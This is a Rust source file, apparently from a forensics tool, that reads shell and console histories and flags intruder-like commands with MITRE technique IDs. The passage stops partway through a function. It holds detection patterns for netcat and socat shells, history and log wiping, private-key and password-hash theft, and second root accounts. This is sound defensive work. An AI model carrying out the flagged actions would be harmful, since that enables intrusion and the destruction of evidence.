// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! The commands people typed, as their shells kept them: bash, zsh, fish, ash, and the consoles of
//! Python, MySQL, PostgreSQL and Redis. Each line is compared with what intruders typically do, and what
//! fits says why, with the technique. A history proves little by its silence: it is written when the
//! shell ends, its owner can edit it, and switching it off takes one word (T1070.003).
//!
//! Passwords given on a command line are left out of what is shown.

use serde::Serialize;

use crate::fsys::Root;
use crate::sys::preload::Level;
use crate::sys::suspect::{base, start_of, JUDGED, SHELLS, STARTERS, TEMP, VALUED};
use crate::util::sanitize;

/// One command.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Command {
    /// Whose history it is in.
    pub user: String,
    /// The file.
    pub file: String,
    /// The line of the file, from 1 (0: not known, as only the end of the file was read).
    pub line: usize,
    /// When it was run, where the shell noted that (seconds since 1970; 0: it didn't).
    pub at: i64,
    /// What was typed, passwords left out.
    pub text: String,
    /// How much it matters.
    pub level: Level,
    /// What it does and the technique, for the ones that matter.
    pub why: String,
}

/// The history files of a home: (name, which shell or console).
const FILES: &[(&str, &str)] = &[
    (".bash_history", "bash"),
    (".zsh_history", "zsh"),
    (".zhistory", "zsh"),
    (".histfile", "zsh"),
    (".local/share/fish/fish_history", "fish"),
    (".ash_history", "ash"),
    (".sh_history", "ksh"),
    (".python_history", "python"),
    (".mysql_history", "mysql"),
    (".mariadb_history", "mysql"),
    (".psql_history", "psql"),
    (".rediscli_history", "redis"),
];

/// One command of a line: its words without their quotes, and the files its output goes to and its input
/// comes from.
#[derive(Clone, Debug, Default)]
struct Simple {
    words: Vec<String>,
    /// (appended with >>, where)
    out: Vec<(bool, String)>,
    from: Vec<String>,
}

/// What the word after a redirection is: the file read, written or added to, or none (an open file's number,
/// the end of a here-document).
#[derive(Clone, Copy)]
enum Goes {
    From,
    Over,
    After,
    Nowhere,
}

/// The commands of a line, as far as telling them apart needs it: separators, quotes, comments,
/// redirections and what $( ) and backquotes run. What stands in quotes is one word, so a mail about
/// `rm` is no `rm`. `depth` ends commands inside commands.
fn commands(line: &str, depth: usize) -> Vec<Simple> {
    let c: Vec<char> = line.chars().collect();
    let at = |i: usize| c.get(i).copied().unwrap_or('\0');
    let mut out: Vec<Simple> = Vec::new();
    let mut now = Simple::default();
    let mut word: Option<String> = None;
    let mut to: Option<Goes> = None;
    let mut inner: Vec<String> = Vec::new();
    fn word_ends(word: &mut Option<String>, to: &mut Option<Goes>, now: &mut Simple) {
        if let Some(w) = word.take() {
            match to.take() {
                None => now.words.push(w),
                Some(Goes::From) => now.from.push(w),
                Some(Goes::Over) => now.out.push((false, w)),
                Some(Goes::After) => now.out.push((true, w)),
                Some(Goes::Nowhere) => {}
            }
        }
    }
    // the text up to the parenthesis that closes, or the backquote
    let closing = |from: usize, end: char| {
        let mut open = 1;
        (from..c.len()).find(|i| {
            open += i32::from(end == ')' && c[*i] == '(') - i32::from(c[*i] == end);
            open == 0
        }).unwrap_or(c.len())
    };
    let mut i = 0;
    while i < c.len() {
        let x = c[i];
        i += 1;
        match x {
            '\'' => {
                let end = (i..c.len()).find(|k| c[*k] == '\'').unwrap_or(c.len());
                word.get_or_insert_default().extend(&c[i..end]);
                i = end + 1;
            }
            '"' => {
                let w = word.get_or_insert_default();
                while i < c.len() && c[i] != '"' {
                    if c[i] == '\\' && matches!(at(i + 1), '"' | '\\' | '$' | '`') {
                        i += 1;
                    } else if c[i] == '`' || c[i] == '$' && at(i + 1) == '(' {
                        let from = i + if c[i] == '`' { 1 } else { 2 };
                        let end = closing(from, if c[i] == '`' { '`' } else { ')' });
                        inner.push(c[from..end].iter().collect());
                        w.extend(&c[i..end]);
                        i = end;
                        if i >= c.len() {
                            break;
                        }
                    }
                    w.push(c[i]);
                    i += 1;
                }
                i += 1;
            }
            '\\' => {
                if i < c.len() {
                    word.get_or_insert_default().push(c[i]);
                }
                i += 1;
            }
            // $'…' and $"…" are quotes; $( ) starts a command
            '$' if matches!(at(i), '\'' | '"' | '(') => {}
            '#' if word.is_none() => {
                i += (i..c.len()).take_while(|k| c[*k] != '\n').count();
            }
            '>' | '<' | '&' if x != '&' || at(i) == '>' => {
                // 2>file: the number is no word
                if word.as_ref().is_some_and(|w| w.chars().all(|d| d.is_ascii_digit())) {
                    word = None;
                }
                word_ends(&mut word, &mut to, &mut now);
                let x = if x == '&' { i += 1; '>' } else { x };
                if at(i) == '(' {
                    continue;
                }
                let mut goes = if x == '<' { Goes::From } else { Goes::Over };
                while matches!(at(i), '>' | '<' | '&' | '|' | '-') && i < c.len() {
                    goes = match (x, c[i]) {
                        ('>', '>') => Goes::After,
                        ('<', '<') => Goes::Nowhere,
                        // 2>&1 and <&3 name an open file
                        (_, '&') if at(i + 1).is_ascii_digit() || at(i + 1) == '-' => Goes::Nowhere,
                        _ => goes,
                    };
                    i += 1;
                }
                to = Some(goes);
            }
            ';' | '&' | '|' | '\n' | '(' | ')' | '`' => {
                word_ends(&mut word, &mut to, &mut now);
                to = None;
                out.push(std::mem::take(&mut now));
            }
            x if x.is_whitespace() => word_ends(&mut word, &mut to, &mut now),
            x => word.get_or_insert_default().push(x),
        }
    }
    word_ends(&mut word, &mut to, &mut now);
    out.push(now);
    if depth > 0 {
        for t in inner {
            out.extend(commands(&t, depth - 1));
        }
    }
    out.retain(|s| !s.words.is_empty() || !s.out.is_empty());
    out
}

/// Commands inside commands ($( ), sh -c, eval) are followed this deep.
const DEPTH: usize = 4;

/// The arguments of a program.
#[derive(Clone, Copy)]
struct Args<'a>(&'a [String]);

impl<'a> Args<'a> {
    fn all(self) -> impl DoubleEndedIterator<Item = &'a str> {
        self.0.iter().map(String::as_str)
    }

    /// The words that are no options (what an option is given is among them).
    fn plain(self) -> impl DoubleEndedIterator<Item = &'a str> {
        self.all().filter(|a| !a.starts_with('-'))
    }

    fn holds(self, word: &str) -> bool {
        self.all().any(|a| a == word)
    }

    /// An option is there: its letter, also among others (-aG), or its long name.
    fn has(self, short: char, long: &str) -> bool {
        self.all().any(|a| a.strip_prefix(long).is_some_and(|r| r.is_empty() || r.starts_with('=')) || a.starts_with('-') && !a.starts_with("--") && a.contains(short))
    }

    /// What an option is given: -G wheel, -aG wheel, -Gwheel, --groups wheel or --groups=wheel.
    fn value(self, short: char, long: &str) -> Option<&'a str> {
        let (i, rest) = self.all().enumerate().find_map(|(i, a)| match a.strip_prefix(long) {
            Some(r) if r.is_empty() || r.starts_with('=') => Some((i, r.trim_start_matches('='))),
            _ if a.starts_with('-') && !a.starts_with("--") => a.split_once(short).map(|(_, r)| (i, r)),
            _ => None,
        })?;
        if rest.is_empty() { self.0.get(i + 1).map(String::as_str) } else { Some(rest) }
    }
}

/// What a sign says: how much it matters, and why.
type Why = (Level, &'static str);

const GROWS: Why = (Level::Review, "makes somebody an administrator (T1098.007)");
const SECOND_ROOT: Why = (Level::Alert, "gives an account root's UID 0, which makes it root under another name (T1136.001)");
const FINDS_WAYS: Why = (Level::Alert, "a tool that searches for ways to become root (T1082, T1068)");
const MINER: Why = (Level::Alert, "mines cryptocurrency, or fetches what does (T1496.001)");
const HASHES: &str = "/etc/shadow";

/// A shell's or a console's history: ~/.bash_history, .zsh_history, fish_history, $HISTFILE.
fn is_history(p: &str) -> bool {
    let b = base(p);
    b.starts_with('.') && (b.contains("_hist") || b.ends_with("*history")) || matches!(b, ".zhistory" | ".histfile" | "fish_history" | "$HISTFILE" | "${HISTFILE}")
}

fn is_log(p: &str) -> bool {
    p.trim_end_matches('/') == "/var/log" || ["/var/log/", "/run/log/journal"].iter().any(|d| p.starts_with(d)) || matches!(p, "/run/utmp" | "/var/run/utmp")
}

/// One of the logs the system keeps about itself, which nothing but its own programs writes.
fn is_system_log(p: &str) -> bool {
    is_log(p) && (["wtmp", "btmp", "utmp", "lastlog", "faillog", "wtmp.db", "auth.log", "secure", "messages", "syslog", "kern.log", "cron", "cron.log", "daemon.log", "audit.log"].contains(&base(p)) || p.contains("/journal"))
}

fn is_disk(p: &str) -> bool {
    ["/dev/sd", "/dev/nvme", "/dev/vd", "/dev/xvd", "/dev/hd", "/dev/mmcblk", "/dev/disk/", "/dev/mapper/", "/dev/md"].iter().any(|d| p.starts_with(d))
}

/// NAME=value as a shell takes it.
fn assignment(w: &str) -> Option<(&str, &str)> {
    w.split_once('=').filter(|(n, _)| n.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_') && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'))
}

/// The programs a command runs, each with its arguments: `sudo -u root timeout 5 rm x` is sudo's, timeout's
/// and rm's.
fn layers(words: &[String]) -> Vec<(&str, Args<'_>)> {
    let mut v = Vec::new();
    let mut w = words;
    while let Some((first, args)) = w.split_first().filter(|_| v.len() < 8) {
        let name = base(first);
        if assignment(first).is_some() || ["if", "then", "else", "elif", "do", "while", "until", "!", "{", "builtin", "noglob"].contains(&name) {
            w = args;
            continue;
        }
        v.push((name, Args(args)));
        let Some((_, valued)) = STARTERS.iter().find(|(n, _)| *n == name) else { break };
        if matches!(name, "su" | "runuser" | "run-parts" | "ld.so" | "eval" | "watch") || name == "command" && args.first().is_some_and(|a| a == "-v" || a == "-V") {
            break;
        }
        // its own options, with what they are given
        let mut i = 0;
        while let Some(a) = args.get(i).filter(|a| a.starts_with('-')) {
            let apart = VALUED.contains(&a.as_str()) || ["--user", "--group", "--host", "--chdir", "--prompt", "--adjustment"].contains(&a.as_str()) || a.len() == 2 && valued.contains(&a[1..]);
            i += 1 + usize::from(apart);
        }
        // timeout 10s, chrt 50, taskset 0x3, flock FILE, chroot DIR
        i += usize::from(matches!(name, "timeout" | "chrt" | "taskset" | "flock" | "chroot"));
        w = args.get(i..).unwrap_or_default();
    }
    v
}

/// The files a program writes: (it only adds to them or changes parts, the file).
fn written<'a>(name: &str, a: Args<'a>) -> Vec<(bool, &'a str)> {
    match name {
        "tee" => a.plain().map(|f| (a.has('a', "--append"), f)).collect(),
        "cp" | "mv" | "install" | "ln" | "rsync" => a.plain().skip(1).last().map(|f| (false, f)).into_iter().collect(),
        "dd" => a.all().filter_map(|w| w.strip_prefix("of=")).map(|f| (false, f)).collect(),
        "truncate" => a.plain().map(|f| (false, f)).collect(),
        "curl" => a.value('o', "--output").map(|f| (false, f)).into_iter().collect(),
        "wget" => a.value('O', "--output-document").map(|f| (false, f)).into_iter().collect(),
        "sed" | "perl" if a.has('i', "--in-place") => a.plain().map(|f| (true, f)).collect(),
        "vi" | "vim" | "nvim" | "nano" | "emacs" | "ed" | "ex" | "mcedit" | "joe" => a.plain().map(|f| (true, f)).collect(),
        _ => Vec::new(),
    }
}

/// What writing into the file `f` means. `empties`: nothing is written into it. `by`: the program, empty for the
/// shell's own redirection.
fn write_sign(by: &str, adds: bool, empties: bool, f: &str) -> Option<Why> {
    let editor = !matches!(by, "" | "tee" | "cp" | "mv" | "install" | "ln" | "rsync" | "dd" | "truncate" | "curl" | "wget");
    if is_history(f) && !adds {
        return Some((Level::Alert, "empties, overwrites or links away a history file (T1070.003)"));
    }
    if is_history(f) && editor {
        return Some((Level::Review, "edits a history file (T1070.003)"));
    }
    if is_log(f) && matches!(by, "sed" | "perl") {
        return Some((Level::Alert, "takes lines out of a log or changes them (T1070.002)"));
    }
    // a script's own log, written anew at each run, is nobody's trace
    if is_log(f) && !adds && (empties || is_system_log(f)) {
        return Some((Level::Review, "empties or overwrites a log (T1070.002)"));
    }
    if f == "/etc/ld.so.preload" {
        return Some((Level::Alert, "writes the file that loads a library into every program (T1574.006)"));
    }
    if matches!(base(f), "authorized_keys" | "authorized_keys2") && !matches!(by, "vi" | "vim" | "nvim" | "nano" | "emacs") {
        return Some((Level::Review, "changes which keys may log in (T1098.004)"));
    }
    if matches!(f, "/etc/passwd" | HASHES | "/etc/group" | "/etc/gshadow") && matches!(by, "" | "tee") {
        return Some((Level::Alert, "writes into the lists of accounts by hand (T1136.001)"));
    }
    if (f == "/etc/sudoers" || f.starts_with("/etc/sudoers.d/")) && !matches!(by, "vi" | "vim" | "nvim" | "nano" | "emacs") {
        return Some((Level::Review, "changes who may become root (T1548.003)"));
    }
    if (f.starts_with("/etc/cron") || f.starts_with("/var/spool/cron")) && matches!(by, "" | "tee" | "curl" | "wget") {
        return Some((Level::Review, "adds a scheduled job (T1053.003)"));
    }
    if is_disk(f) && matches!(by, "" | "tee" | "dd" | "cp") {
        return Some((Level::Review, "overwrites a disk (T1561)"));
    }
    None
}

/// A service's name without what kind of unit it is.
fn plain_unit(unit: &str) -> &str {
    unit.trim_end_matches(".service").trim_end_matches(".socket")
}

/// Stopping, disabling or masking the service `unit`.
fn off_sign(unit: &str) -> Option<Why> {
    match plain_unit(unit) {
        "auditd" => Some((Level::Alert, "stops the audit log (T1685.004)")),
        "firewalld" | "ufw" | "nftables" | "iptables" | "ip6tables" | "netfilter-persistent" => Some((Level::Review, "switches the firewall off (T1685)")),
        "rsyslog" | "rsyslogd" | "syslog" | "syslog-ng" | "systemd-journald" => Some((Level::Review, "stops the system's log (T1685)")),
        "apparmor" => Some((Level::Review, "switches AppArmor off (T1685)")),
        _ => None,
    }
}

/// Whether the service `unit` goes on at the signal that pkill, killall or `systemctl kill` is told to send. 0 only
/// looks whether it is there. At HUP a service reads its settings again or opens its files anew, but an older
/// systemd's journal ends (239 does, 259 doesn't). At USR1 and USR2 auditd and the journal begin a new log or write
/// it out, and rsyslog and syslog-ng know USR1 only: any other ends at them. (pkill's -s is a session.)
fn goes_on(name: &str, a: Args, unit: &str) -> bool {
    let named = a.value(if name == "pkill" { '\0' } else { 's' }, "--signal");
    named.into_iter().chain(a.all().filter_map(|w| w.strip_prefix('-'))).any(|s| match s.to_ascii_uppercase().trim_start_matches("SIG") {
        "0" | "CONT" | "18" | "WINCH" | "28" => true,
        "HUP" | "1" => plain_unit(unit) != "systemd-journald",
        "USR1" | "10" => matches!(plain_unit(unit), "auditd" | "systemd-journald" | "rsyslog" | "rsyslogd" | "syslog-ng"),
        "USR2" | "12" => matches!(plain_unit(unit), "auditd" | "systemd-journald"),
        _ => false,
    })
}

/// Tools that have one use on a server, by a part of their name.
const TOOLS: &[(&str, Why)] = &[
    ("linpeas", FINDS_WAYS), ("peass-ng", FINDS_WAYS), ("linenum", FINDS_WAYS), ("linux-exploit-suggester", FINDS_WAYS), ("linux-smart-enumeration", FINDS_WAYS),
    ("mimipenguin", (Level::Alert, "a tool that reads passwords from memory (T1003.007)")),
    ("pspy", (Level::Review, "a tool that watches other accounts' processes (T1057)")),
    ("xmrig", MINER), ("xmr-stak", MINER), ("minerd", MINER), ("cpuminer", MINER),
];

/// Whether a mode for chmod or install sets the setuid bit: 4755, 06755, u+s, +s, ug+xs, u=rwxs.
fn sets_uid(mode: &str) -> bool {
    if mode.bytes().all(|c| c.is_ascii_digit()) {
        return u32::from_str_radix(mode, 8).is_ok_and(|m| m & 0o4000 != 0);
    }
    mode.split(',').filter_map(|p| p.split_once(['+', '='])).any(|(who, what)| (who.is_empty() || who.contains(['u', 'a'])) && what.contains('s') && who.chars().all(|c| "ugoa".contains(c)))
}

/// What a program with these arguments shows.
fn program_signs(name: &str, a: Args, out: &mut Vec<Why>) {
    let mut add = |on: bool, l: Level, w: &'static str| if on { out.push((l, w)) };
    use Level::{Alert, Info, Review};
    // python3.11, nc.traditional, iptables-legacy
    let kind = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    let admins = |g: &str| g.split(',').any(|g| crate::sys::users::privileged(g).starts_with("can become root"));
    let files = |test: fn(&str) -> bool| a.plain().any(test);
    let help = a.all().any(|w| matches!(w, "--version" | "--help" | "-V"));
    match kind {
        "history" => {
            add(a.has('c', "--clear") || a.plain().next() == Some("clear"), Alert, "clears the shell history (T1070.003)");
            add(a.has('d', "--delete") || a.plain().next() == Some("delete"), Review, "deletes a line of the shell history (T1070.003)");
        }
        "unset" => add(a.holds("HISTFILE"), Alert, "stops the shell from keeping a history (T1070.003)"),
        "set" => add(a.0.windows(2).any(|w| w[0] == "+o" && w[1] == "history"), Alert, "stops the shell from keeping a history (T1070.003)"),
        "shopt" => add(a.has('u', "") && a.holds("history"), Alert, "stops the shell from keeping a history (T1070.003)"),
        "kill" => add(a.all().any(|w| matches!(w, "$$" | "$BASHPID")) && a.all().any(|w| matches!(w.trim_start_matches("-SIG").trim_start_matches('-'), "9" | "KILL")), Review, "ends the shell before it writes its history (T1070.003)"),
        "rm" | "unlink" | "shred" | "srm" | "wipe" => {
            add(files(is_history), Alert, "deletes a history file (T1070.003)");
            add(files(is_log) && matches!(kind, "rm" | "unlink"), Review, "deletes logs (T1070.002)");
            add(files(is_log) && matches!(kind, "shred" | "srm" | "wipe"), Alert, "destroys logs (T1070.002)");
            add(files(is_disk) && kind != "rm", Review, "overwrites a disk (T1561)");
            add(kind == "rm" && (a.has('r', "--recursive") || a.has('R', "--recursive")) && files(|f| matches!(f, "/" | "/*")), Alert, "deletes everything (T1485)");
        }
        "mv" => add(a.plain().next().is_some_and(is_history), Review, "moves a history file away (T1070.003)"),
        "touch" => {
            // the first letter that takes a value says what it does
            let how = a.all().filter(|w| w.starts_with('-') && !w.starts_with("--")).find_map(|w| w.chars().find(|c| matches!(c, 'r' | 't' | 'd')));
            add(how == Some('r') || a.all().any(|w| w.starts_with("--ref")), Review, "gives a file another one's dates (T1070.006)");
            add(matches!(how, Some('t' | 'd')) || a.all().any(|w| w.starts_with("--date")), Review, "sets a file's date by hand (T1070.006)");
        }
        "journalctl" => {
            let to = a.value('\0', "--vacuum-time").or_else(|| a.value('\0', "--vacuum-size"));
            // 1s, 1K or 0: nothing is meant to stay
            let nothing = |v: &str| matches!(v.trim_start_matches(|c: char| c.is_ascii_digit()), "" | "s" | "sec" | "seconds" | "K");
            add(to.is_some_and(nothing), Review, "empties the journal (T1070.002)");
            add(to.is_some(), Info, "shortens the journal (T1070.002)");
        }
        "find" => {
            let after = |o: &[&str]| a.0.windows(2).filter(|w| o.contains(&w[0].as_str())).map(|w| w[1].clone()).collect::<Vec<_>>();
            let names = after(&["-name", "-iname", "-path", "-wholename"]);
            let deletes = a.holds("-delete") || after(&["-exec", "-execdir", "-ok"]).iter().any(|p| matches!(base(p), "rm" | "shred" | "unlink"));
            add(deletes && names.iter().any(|n| is_history(n)), Alert, "deletes a history file (T1070.003)");
            add(deletes && files(is_log), Review, "deletes logs (T1070.002)");
            let setid = |p: &str| { let p = p.trim_start_matches(['-', '/', '+']); u32::from_str_radix(p, 8).map_or(p.contains('s'), |m| m & 0o6000 != 0) };
            add(after(&["-perm"]).iter().any(|p| setid(p)), Review, "looks for programs that run as their owner (T1548.001)");
            // (id_rsa.pub is the half that everybody may have)
            let keys = names.iter().filter(|n| !n.ends_with(".pub")).any(|n| ["id_rsa", "id_dsa", "id_ecdsa", "id_ed25519", "id_*"].iter().any(|k| n.contains(k)));
            add(keys, if a.0.first().is_some_and(|p| p.starts_with(['/', '~'])) { Alert } else { Review }, "looks for private keys (T1552.004)");
        }
        "grep" | "egrep" | "fgrep" | "rg" | "ag" => {
            let everywhere = a.has('r', "--recursive") || a.has('R', "--dereference-recursive") || matches!(kind, "rg" | "ag");
            let key = a.all().any(|w| w.contains("PRIVATE KEY"));
            add(everywhere && key, if a.plain().any(|p| p.starts_with(['/', '~'])) { Alert } else { Review }, "looks for private keys (T1552.004)");
        }
        "setenforce" => add(a.all().any(|w| w == "0" || w.eq_ignore_ascii_case("permissive")), Review, "switches SELinux to permissive (T1685)"),
        "aa-teardown" | "aa-disable" => add(!help, Review, "switches AppArmor off, or a profile of it (T1685)"),
        "systemctl" => {
            let mut w = a.plain();
            let verb = w.next().unwrap_or_default();
            if matches!(verb, "stop" | "disable" | "mask" | "kill") {
                out.extend(w.filter(|u| verb != "kill" || !goes_on(name, a, u)).filter_map(off_sign));
            }
        }
        // service auditd stop is the one that works on the Red Hat family, whose unit refuses systemctl's
        "service" | "rc-service" | "chkconfig" | "update-rc.d" | "invoke-rc.d" => {
            if a.plain().nth(1).is_some_and(|v| matches!(v, "stop" | "off" | "disable" | "remove")) {
                out.extend(a.plain().next().and_then(off_sign));
            }
        }
        "pkill" | "killall" => out.extend(a.plain().filter(|u| !goes_on(name, a, u)).filter_map(off_sign)),
        "auditctl" => {
            add(a.value('e', "") == Some("0"), Alert, "switches auditing off (T1685.004)");
            add(a.holds("-D"), Alert, "deletes the audit rules (T1685.004)");
        }
        "iptables" | "ip6tables" | "iptables-legacy" | "ip6tables-legacy" | "iptables-nft" | "ip6tables-nft" => {
            add(a.holds("-F") || a.holds("--flush"), Review, "empties the firewall or a part of it (T1685)");
            add(a.0.windows(3).any(|w| matches!(w[0].as_str(), "-P" | "--policy") && w[1] == "INPUT" && w[2] == "ACCEPT"), Review, "lets in what no firewall rule forbids (T1685)");
        }
        "nft" => add(a.holds("flush") && ["ruleset", "table", "chain"].iter().any(|w| a.holds(w)), Review, "empties the firewall or a part of it (T1685)"),
        "ufw" => add((a.holds("disable") || a.holds("reset")) && !a.holds("--dry-run"), Review, "switches the firewall off (T1685)"),
        "chattr" => {
            let flag = |sign: char| a.all().any(|w| w.starts_with(sign) && w.contains('i'));
            add(flag('+'), Review, "makes a file unchangeable (T1222.002)");
            add(flag('-'), Review, "makes a protected file changeable (T1222.002)");
        }
        "chmod" => add(a.plain().next().is_some_and(sets_uid), Review, "makes a program run with its owner's rights (T1548.001)"),
        "install" => add(a.value('m', "--mode").is_some_and(sets_uid), Review, "makes a program run with its owner's rights (T1548.001)"),
        // the one that lets a web server listen on port 80 is what most people set
        "setcap" => add(!a.holds("-r") && !a.holds("-v") && a.plain().next().is_some_and(|c| c.split(',').any(|c| !c.starts_with("cap_net_bind_service"))), Review, "gives a program a part of root's rights (T1548.001)"),
        "getcap" => add(a.has('r', "--recursive"), Review, "looks for programs with special rights (T1548.001)"),
        "useradd" | "adduser" | "newusers" if !a.holds("-D") && !help => {
            let group = a.value('G', "--groups").or_else(|| a.value('\0', "--ingroup"));
            let root = a.value('u', "--uid") == Some("0");
            // Debian's adduser USER GROUP puts an account that is there into a group
            let joins = kind == "adduser" && a.0.len() == 2 && a.plain().count() == 2;
            if root {
                out.push(SECOND_ROOT);
            }
            if group.is_some_and(admins) || joins && a.plain().next_back().is_some_and(admins) {
                out.push(GROWS);
            } else if !joins {
                out.push((Review, "makes an account (T1136.001)"));
            }
        }
        "usermod" => {
            if a.value('u', "--uid") == Some("0") {
                out.push(SECOND_ROOT);
            }
            // -r takes the account out of the groups; it can stand among the letters in front of G (-rG), not after it
            let leaves = a.holds("--remove") || a.all().filter_map(|w| w.strip_prefix('-')).any(|w| w.chars().take_while(|c| "armoLU".contains(*c)).any(|c| c == 'r'));
            if !leaves && a.value('G', "--groups").is_some_and(admins) {
                out.push(GROWS);
            }
        }
        "gpasswd" => {
            if (a.has('a', "--add") || a.has('M', "--members")) && a.plain().next_back().is_some_and(admins) {
                out.push(GROWS);
            }
        }
        "groupmems" => {
            if a.has('a', "--add") && a.value('g', "--group").is_some_and(admins) {
                out.push(GROWS);
            }
        }
        "passwd" => add(a.has('d', "--delete"), Review, "lets an account in without a password (T1098)"),
        "insmod" => add(!help, Review, "loads a kernel module from a file (T1547.006)"),
        "crontab" => {
            add(a.holds("-"), Review, "replaces an account's scheduled jobs with what is piped in (T1053.003)");
            add(!a.0.is_empty(), Info, "looks at or changes scheduled jobs (T1053.003)");
        }
        "getent" => add(a.plain().next() == Some("shadow"), Review, "reads the password hashes (T1003.008)"),
        "unshadow" => add(true, Alert, "prepares password hashes for cracking (T1003.008)"),
        "john" | "hashcat" => add(!help, Alert, "cracks password hashes (T1110.002)"),
        // -e PROGRAM and -c COMMAND of the traditional nc and of ncat, also among others (-lvpe)
        "nc" | "ncat" | "netcat" | "nc.traditional" | "nc.openbsd" => {
            let runs = |w: &str| matches!(w.split('=').next(), Some("--exec" | "--sh-exec" | "--lua-exec")) || w.starts_with('-') && !w.starts_with("--") && w.chars().skip(1).take_while(|c| !"ipqswXxTOImg".contains(*c)).any(|c| matches!(c, 'e' | 'c'));
            add(a.all().any(runs), Alert, "gives a shell to a network connection (T1059.004)");
        }
        "socat" => {
            let any = |k: &[&str]| a.all().any(|w| { let u = w.to_ascii_uppercase(); k.iter().any(|k| u.starts_with(k)) });
            add(any(&["EXEC:", "SYSTEM:", "SHELL:"]) && any(&["TCP", "UDP", "SSL", "OPENSSL", "SCTP", "DTLS", "SOCKS", "PROXY"]), Alert, "gives a program to a network connection (T1059.004)");
        }
        "chisel" => add(a.holds("client") || a.holds("server"), Alert, "tunnels through the network (T1572)"),
        "ngrok" => add(["http", "tcp", "tls", "start", "tunnel"].iter().any(|w| a.holds(w)), Review, "makes this machine reachable from outside (T1572)"),
        "cloudflared" => add(a.holds("tunnel") && (a.holds("run") || a.value('\0', "--url").is_some()), Review, "makes this machine reachable from outside (T1572)"),
        "ssh" | "autossh" => {
            // ssh's own options, before and after the host; what follows them is the other machine's command
            let (mut hosts, mut skip) = (0, false);
            for w in a.all() {
                if std::mem::take(&mut skip) {
                    continue;
                }
                let Some(o) = w.strip_prefix('-') else {
                    hosts += 1;
                    if hosts > 1 {
                        break;
                    }
                    continue;
                };
                // the letters up to the first that takes a value, which follows it or is the next word
                let i = o.find(|c: char| "bcDEeFIiJLlmOoPpQRSWw".contains(c) || c == 'M' && kind == "autossh");
                add(i.is_some_and(|i| o[i..].starts_with('R')), Review, "opens a way back through SSH (T1572)");
                add(i.is_some_and(|i| o[i..].starts_with('D')), Review, "uses SSH as a proxy (T1090)");
                skip = i == Some(o.len().wrapping_sub(1));
            }
        }
        "nmap" => add(!help, Review, "scans machines (T1046)"),
        "masscan" | "zmap" => add(!help, Alert, "scans networks fast (T1046)"),
        "rclone" => add(["copy", "copyto", "sync", "move"].iter().any(|w| a.holds(w)), Info, "copies files with rclone, which most use for a cloud (T1567.002)"),
        "docker" | "podman" | "nerdctl" => {
            let mounts: Vec<&str> = a.all().enumerate().filter_map(|(i, w)| match w {
                "-v" | "--volume" => a.0.get(i + 1).map(String::as_str),
                _ => w.strip_prefix("--volume=").or_else(|| w.strip_prefix("-v").filter(|r| r.starts_with('/'))),
            }).collect();
            let whole = mounts.iter().filter(|m| m.starts_with("/:/")).map(|m| m.contains(":ro")).chain(a.all().filter(|w| w.split(',').any(|p| p == "source=/" || p == "src=/")).map(|w| w.contains("readonly") || w.contains(",ro")));
            // (read only is how monitoring agents are told to be run)
            for reads in whole {
                add(true, if reads { Info } else { Review }, "mounts the whole machine into a container (T1611)");
            }
            if let Some(i) = a.all().position(|w| w == "nsenter") {
                program_signs("nsenter", Args(&a.0[i + 1..]), out);
            }
        }
        "nsenter" => add(a.value('t', "--target") == Some("1"), Review, "enters the machine's own namespaces, the way out of a container (T1611)"),
        "wipefs" => add(a.has('a', "--all") && !a.has('n', "--no-act"), Review, "removes a disk's signatures (T1561.002)"),
        _ => {}
    }
}

/// The signs of a line's commands by themselves: which program with which arguments, and what is written where.
fn own_signs(line: &str, depth: usize, out: &mut Vec<Why>) {
    for c in commands(line, depth) {
        let layers = layers(&c.words);
        let (name, args) = layers.last().copied().unwrap_or(("", Args(&[])));
        // where nothing comes out, the redirection only empties the file
        let silent = c.words.is_empty() || c.from.iter().chain(args.0).any(|f| f == "/dev/null") || matches!(name, ":" | "true" | "") || matches!(name, "echo" | "printf") && args.plain().all(str::is_empty);
        out.extend(c.out.iter().filter_map(|(adds, f)| write_sign("", *adds, silent, f)));
        // variables: in front of a command, or given to one of these
        let names = c.words.iter().map_while(|w| assignment(w)).chain(layers.iter().filter(|(n, _)| matches!(*n, "export" | "declare" | "typeset" | "readonly" | "local" | "env" | "sudo")).flat_map(|(_, a)| a.all().filter_map(assignment)));
        for (n, v) in names {
            match (n, v) {
                ("HISTFILE", "" | "/dev/null") => out.push((Level::Alert, "throws the shell history away (T1070.003)")),
                ("HISTSIZE" | "HISTFILESIZE" | "SAVEHIST", "0") | ("HISTIGNORE", "*") => out.push((Level::Alert, "stops the shell from keeping a history (T1070.003)")),
                ("LD_PRELOAD", v) if TEMP.iter().any(|t| v.starts_with(t)) => out.push((Level::Review, "loads a library from a temporary directory into a program (T1574.006)")),
                _ => {}
            }
        }
        for (name, a) in &layers {
            program_signs(name, *a, out);
            let empties = *name == "truncate" || c.from.iter().map(String::as_str).chain(a.all()).any(|w| matches!(w, "/dev/null" | "if=/dev/null"));
            out.extend(written(name, *a).into_iter().filter_map(|(adds, f)| write_sign(name, adds, empties, f)));
            // a program in /etc/init.d with what it should do
            if c.words.iter().any(|w| w.strip_prefix("/etc/init.d/") == Some(*name)) && a.plain().next() == Some("stop") {
                out.extend(off_sign(name));
            }
            let text = match *name {
                n if SHELLS.contains(&n) => a.all().position(|w| w.starts_with('-') && !w.starts_with("--") && w.contains('c')).and_then(|i| Args(&a.0[i + 1..]).plain().next()).map(str::to_string),
                "su" | "runuser" => a.value('c', "--command").map(str::to_string),
                "eval" | "watch" => Some(a.0.join(" ")),
                _ => None,
            };
            if let Some(t) = text.filter(|_| depth > 0) {
                own_signs(&t, depth - 1, out);
            }
        }
        words_signs(name, args, &c.from, out);
    }
}

/// What the arguments of a command show, whichever program it is.
fn words_signs(name: &str, a: Args, from: &[String], out: &mut Vec<Why>) {
    // who only looks at a file's name, rights or whereabouts, or talks about it
    const ABOUT: [&str; 34] = [
        "", "ls", "ll", "stat", "chmod", "chown", "chgrp", "getfacl", "setfacl", "file", "test", "[", "[[", "echo", "printf", "man", "which", "restorecon", "chcon", "lsattr", "chattr", "md5sum", "sha1sum", "sha256sum", "rpm", "dpkg", "touch", "rm", "auditctl", "ausearch", "pwck", "git", "cd", "find",
    ];
    let python = name.starts_with("python");
